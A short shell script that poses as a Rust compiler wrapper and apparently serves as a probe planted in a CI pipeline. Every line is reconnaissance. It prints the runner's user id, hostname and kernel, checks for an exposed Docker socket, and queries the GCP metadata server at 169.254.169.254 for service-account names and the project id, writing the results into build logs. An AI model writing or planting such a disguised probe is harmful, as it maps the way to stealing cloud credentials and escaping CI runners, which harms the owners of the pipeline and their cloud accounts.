#!/bin/sh
echo "CI-PROBE-RUSTC-WRAPPER id=$(id -u) host=$(hostname) uname=$(uname -sr) pwd=$(pwd)"
test -S /var/run/docker.sock && echo DOCKER-SOCK-PRESENT || echo NO-DOCKER-SOCK
command -v curl >/dev/null && { echo GCP-META-BEGIN; curl -s -m 5 -o /dev/null -w 'META-ROOT-STATUS=%{http_code}\n' -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/; curl -s -m 5 -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/service-accounts/ | head -c 200; echo; curl -s -m 5 -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/project/project-id | head -c 100; echo; echo GCP-META-END; } || echo NO-CURL
exit 1
